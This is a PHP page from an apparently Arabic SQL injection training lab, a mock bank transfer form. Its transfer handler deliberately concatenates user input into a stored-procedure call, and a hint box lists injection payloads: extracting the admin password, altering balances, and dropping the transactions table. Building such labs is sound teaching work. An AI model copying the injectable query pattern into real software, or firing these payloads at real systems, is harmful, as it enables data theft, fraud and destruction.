<?php
require_once '../db.php';

$error = '';
$success = '';
$transfer_result = null;
$balance_info = null;

// الحصول على رصيد المستخدم
function get_user_balance($conn, $username) {
    $query = "SELECT username, balance FROM users WHERE username = '" . mysqli_real_escape_string($conn, $username) . "'";
    $result = $conn->query($query);
    if ($result && $result->num_rows > 0) {
        return $result->fetch_assoc();
    }
    return null;
}

// معالجة التحويل
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['action']) && $_POST['action'] === 'transfer') {
    $from_user = $_POST['from_user'] ?? '';
    $to_user = $_POST['to_user'] ?? '';
    $amount = $_POST['amount'] ?? 0;
    
    // التحقق من صحة المبلغ
    if (!is_numeric($amount) || $amount <= 0) {
        $error = "المبلغ غير صحيح";
    } else {
        // ⚠️ استدعاء Stored Procedure الضعيف
        // الثغرة: الـ procedure يستخدم CONCAT بدلاً من prepared statements
        $query = "CALL transfer_money('$from_user', '$to_user', $amount)";
        
        try {
            $result = $conn->query($query);
            
            if ($result) {
                $data = $result->fetch_assoc();
                if ($data['status'] === 'success') {
                    $success = $data['message'];
                    $transfer_result = $data;
                    
                    // عرض الأرصدة الجديدة
                    $balance_info = [
                        'from' => get_user_balance($conn, $from_user),
                        'to' => get_user_balance($conn, $to_user)
                    ];
                } else {
                    $error = $data['message'];
                }
            } else {
                show_sql_error($conn->error, $query);
            }
            
            log_attempt(6, $from_user . ' -> ' . $to_user, $amount, $result ? 1 : 0);
        } catch (Exception $e) {
            show_sql_error($e->getMessage(), $query);
        }
    }
}

// معالجة الاستعلام عن الرصيد
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['action']) && $_POST['action'] === 'check_balance') {
    $username = $_POST['username'] ?? '';
    $balance_info = ['check' => get_user_balance($conn, $username)];
}
?>

<!DOCTYPE html>
<html lang="ar" dir="rtl">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>المختبر 6 - Stored Procedure Injection</title>
    <style>
        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
        }
        body {
            font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif;
            background: linear-gradient(135deg, #dc2626 0%, #991b1b 100%);
            min-height: 100vh;
            display: flex;
            justify-content: center;
            align-items: center;
            padding: 20px;
        }
        .container {
            background: white;
            padding: 40px;
            border-radius: 15px;
            box-shadow: 0 15px 35px rgba(0,0,0,0.3);
            width: 100%;
            max-width: 900px;
        }
        .header {
            text-align: center;
            margin-bottom: 30px;
        }
        .header h1 {
            color: #dc2626;
            font-size: 2em;
            margin-bottom: 5px;
        }
        .lab-info {
            background: #fee2e2;
            border-right: 4px solid #dc2626;
            padding: 15px;
            margin-bottom: 25px;
            border-radius: 5px;
        }
        .lab-info h3 {
            color: #991b1b;
            margin-bottom: 8px;
        }
        .form-group {
            margin-bottom: 20px;
        }
        .form-group label {
            display: block;
            margin-bottom: 8px;
            color: #333;
            font-weight: 500;
        }
        .form-group input {
            width: 100%;
            padding: 12px;
            border: 2px solid #ddd;
            border-radius: 8px;
            font-size: 1em;
        }
        .form-row {
            display: grid;
            grid-template-columns: 1fr 1fr;
            gap: 15px;
        }
        .btn {
            width: 100%;
            padding: 15px;
            background: linear-gradient(135deg, #dc2626 0%, #991b1b 100%);
            color: white;
            border: none;
            border-radius: 8px;
            font-size: 1.1em;
            font-weight: bold;
            cursor: pointer;
        }
        .alert {
            padding: 15px;
            margin-bottom: 20px;
            border-radius: 8px;
            font-weight: 500;
        }
        .alert-error {
            background: #fee;
            color: #c00;
            border: 2px solid #c00;
        }
        .alert-success {
            background: #efe;
            color: #060;
            border: 2px solid #060;
        }
        .balance-info {
            background: #f0fdf4;
            border: 2px solid #22c55e;
            padding: 20px;
            border-radius: 8px;
            margin-top: 20px;
        }
        .balance-card {
            background: white;
            padding: 15px;
            border-radius: 8px;
            margin: 10px 0;
            border: 1px solid #ddd;
        }
        .hint-box {
            background: #fef9c3;
            border-right: 4px solid #eab308;
            padding: 15px;
            margin-top: 20px;
            border-radius: 5px;
        }
        .hint-box h4 {
            color: #a16207;
            margin-bottom: 8px;
        }
        .hint-box code {
            background: #fef3c7;
            padding: 2px 6px;
            border-radius: 3px;
            color: #92400e;
            display: block;
            margin: 5px 0;
            font-size: 0.85em;
        }
        .procedure-code {
            background: #1e293b;
            color: #e2e8f0;
            padding: 15px;
            border-radius: 8px;
            margin: 15px 0;
            font-family: 'Courier New', monospace;
            font-size: 0.85em;
            overflow-x: auto;
        }
        .back-link {
            display: block;
            text-align: center;
            margin-top: 20px;
            color: #dc2626;
            text-decoration: none;
            font-weight: 500;
        }
        .tabs {
            display: flex;
            gap: 10px;
            margin-bottom: 20px;
        }
        .tab {
            flex: 1;
            padding: 12px;
            background: #f3f4f6;
            border: none;
            border-radius: 8px;
            cursor: pointer;
            font-weight: bold;
        }
        .tab.active {
            background: #dc2626;
            color: white;
        }
        .users-list {
            background: #f8fafc;
            padding: 15px;
            border-radius: 8px;
            margin: 15px 0;
        }
        .users-list h4 {
            color: #1e293b;
            margin-bottom: 10px;
        }
        .users-list ul {
            list-style: none;
        }
        .users-list li {
            padding: 8px;
            border-bottom: 1px solid #e2e8f0;
        }
    </style>
</head>
<body>
    <div class="container">
        <div class="header">
            <h1>💰 المختبر 6 - نظام التحويل البنكي</h1>
            <p class="subtitle">Stored Procedure Injection</p>
        </div>

        <div class="lab-info">
            <h3>المختبر 6 - مستوى خبير</h3>
            <p>⚠️ النظام يستخدم Stored Procedures للتحويلات</p>
            <p>🎯 لكن الإجراء المخزن يحتوي على ثغرة CONCAT!</p>
        </div>

        <?php if ($error): ?>
            <div class="alert alert-error">❌ <?php echo htmlspecialchars($error); ?></div>
        <?php endif; ?>

        <?php if ($success): ?>
            <div class="alert alert-success">✅ <?php echo htmlspecialchars($success); ?></div>
        <?php endif; ?>

        <?php if ($balance_info): ?>
            <div class="balance-info">
                <h3>💳 معلومات الرصيد</h3>
                
                <?php if (isset($balance_info['from']) && $balance_info['from']): ?>
                <div class="balance-card">
                    <p><strong>المُرسِل:</strong> <?php echo htmlspecialchars($balance_info['from']['username']); ?></p>
                    <p><strong>الرصيد:</strong> <?php echo number_format($balance_info['from']['balance'], 2); ?> دج</p>
                </div>
                <?php endif; ?>
                
                <?php if (isset($balance_info['to']) && $balance_info['to']): ?>
                <div class="balance-card">
                    <p><strong>المُستقبِل:</strong> <?php echo htmlspecialchars($balance_info['to']['username']); ?></p>
                    <p><strong>الرصيد:</strong> <?php echo number_format($balance_info['to']['balance'], 2); ?> دج</p>
                </div>
                <?php endif; ?>
                
                <?php if (isset($balance_info['check']) && $balance_info['check']): ?>
                <div class="balance-card">
                    <p><strong>المستخدم:</strong> <?php echo htmlspecialchars($balance_info['check']['username']); ?></p>
                    <p><strong>الرصيد:</strong> <?php echo number_format($balance_info['check']['balance'], 2); ?> دج</p>
                </div>
                <?php endif; ?>
            </div>
        <?php endif; ?>

        <div class="tabs">
            <button class="tab active" onclick="showTab('transfer')">
                💸 تحويل أموال
            </button>
            <button class="tab" onclick="showTab('check')">
                🔍 الاستعلام عن الرصيد
            </button>
        </div>

        <div id="transfer-form">
            <form method="POST" action="">
                <input type="hidden" name="action" value="transfer">
                
                <div class="form-row">
                    <div class="form-group">
                        <label for="from_user">من حساب</label>
                        <input type="text" id="from_user" name="from_user" placeholder="اسم المستخدم المُرسِل" required>
                    </div>

                    <div class="form-group">
                        <label for="to_user">إلى حساب</label>
                        <input type="text" id="to_user" name="to_user" placeholder="اسم المستخدم المُستقبِل" required>
                    </div>
                </div>

                <div class="form-group">
                    <label for="amount">المبلغ (دج)</label>
                    <input type="number" id="amount" name="amount" placeholder="أدخل المبلغ" step="0.01" required>
                </div>

                <button type="submit" class="btn">💸 تنفيذ التحويل</button>
            </form>
        </div>

        <div id="check-form" style="display: none;">
            <form method="POST" action="">
                <input type="hidden" name="action" value="check_balance">
                
                <div class="form-group">
                    <label for="username">اسم المستخدم</label>
                    <input type="text" id="username" name="username" placeholder="أدخل اسم المستخدم" required>
                </div>

                <button type="submit" class="btn">🔍 الاستعلام عن الرصيد</button>
            </form>
        </div>

        <div class="users-list">
            <h4>📋 حسابات متاحة للاختبار:</h4>
            <ul>
                <li>👤 <strong>user1</strong> - الرصيد: 50,000 دج</li>
                <li>👤 <strong>user2</strong> - الرصيد: 75,000 دج</li>
                <li>👤 <strong>user3</strong> - الرصيد: 30,000 دج</li>
                <li>👨‍💼 <strong>admin</strong> - الرصيد: 1,000,000 دج</li>
            </ul>
        </div>

        <div class="hint-box">
            <h4>💡 الحل - استغلال Stored Procedure:</h4>
            
            <h5 style="margin-top: 15px;">الإجراء المخزن الضعيف:</h5>
            <div class="procedure-code">
SET @query = CONCAT('SELECT balance INTO @from_balance 
FROM users WHERE username = "', from_user, '"');
            </div>
            
            <h5 style="margin-top: 15px;">تقنية الاستغلال:</h5>
            <p><strong>من حساب:</strong></p>
            <code>user1" UNION SELECT password FROM users WHERE username="admin</code>
            
            <p><strong>أو لسرقة بيانات:</strong></p>
            <code>user1"; UPDATE users SET balance=999999 WHERE username="user1</code>
            
            <p><strong>أو لاستخراج معلومات:</strong></p>
            <code>user1" OR "1"="1</code>
            
            <p><strong>إلى حساب:</strong> user2</p>
            <p><strong>المبلغ:</strong> 100</p>
            
            <h5 style="margin-top: 15px;">Payload متقدم:</h5>
            <code>user1"; DROP TABLE transactions; --</code>
            <code>user1"; SELECT * FROM sensitive_data; --</code>
            
            <p style="margin-top: 10px; color: #dc2626;">
                <strong>ملاحظة:</strong> الـ Stored Procedure يستخدم CONCAT بدلاً من Prepared Statements!
            </p>
        </div>

        <a href="../index.php" class="back-link">← العودة للصفحة الرئيسية</a>
    </div>

    <script>
        function showTab(tab) {
            const tabs = document.querySelectorAll('.tab');
            tabs.forEach(t => t.classList.remove('active'));
            
            if (tab === 'transfer') {
                document.getElementById('transfer-form').style.display = 'block';
                document.getElementById('check-form').style.display = 'none';
                tabs[0].classList.add('active');
            } else {
                document.getElementById('transfer-form').style.display = 'none';
                document.getElementById('check-form').style.display = 'block';
                tabs[1].classList.add('active');
            }
        }
    </script>
</body>
</html>